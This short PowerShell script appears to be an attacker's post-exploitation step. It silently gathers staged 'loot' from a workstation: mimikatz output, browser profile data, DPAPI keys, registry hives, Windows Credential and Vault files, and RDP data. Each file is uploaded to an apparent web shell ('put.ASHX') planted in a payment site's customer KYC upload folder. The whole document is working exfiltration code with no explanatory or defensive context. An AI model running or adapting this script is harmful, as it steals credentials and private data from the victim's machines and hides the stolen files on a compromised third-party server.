$ErrorActionPreference='SilentlyContinue'
$W='ws03'; $L="C:\Temp\loot\$W"
$B='http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'
$wc=New-Object Net.WebClient
Get-ChildItem $L -Recurse -File | ? { $_.FullName -match '\\mimi\\|Edge User Data|Protect_|NTUSER|\\Credentials|\\Vault|OneDrive_settings|Terminal Server Client|AutomaticDestinations' } | % {
  $rel=$_.FullName.Substring($L.Length+1) -replace '\\','__'
  $n="i230_$W" + '__' + $rel
  try { $wc.UploadFile($B+$n, $_.FullName) | Out-Null; "OK $($_.Length) $n" } catch { "ERR $($_.Length) $n $($_.Exception.Message)" }
}
"=== END"
